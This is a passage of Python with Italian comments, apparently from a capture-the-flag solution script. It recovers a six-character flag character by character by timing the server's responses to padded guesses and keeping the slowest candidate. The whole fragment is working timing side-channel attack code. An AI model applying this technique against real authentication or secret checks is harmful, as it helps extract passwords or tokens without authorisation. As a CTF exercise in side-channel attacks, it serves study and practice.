    return elapsed

def find_next_char(known_prefix):
    """Trova il prossimo carattere misurando i tempi per ogni candidato."""
    timings = []
    for ch in CHARSET:
        candidate = known_prefix + ch
        # Padding: il server richiede lunghezza esattamente 6.
        # Riempiamo con un carattere qualsiasi (es. 'A') per arrivare a 6.
        payload = candidate + "A" * (FLAG_LEN - len(candidate))
        # Misura media su N tentativi per ridurre il rumore
        N = 3
        samples = []
        for _ in range(N):
            samples.append(measure(payload))
        avg = statistics.mean(samples)
        timings.append((avg, ch))
        print(f"  {ch!r}: {avg:.3f}s")
    # Il carattere corretto è quello con tempo medio più alto
    timings.sort(reverse=True)
    best_avg, best_ch = timings[0]
    print(f"  -> scelto {best_ch!r} ({best_avg:.3f}s)")
    return best_ch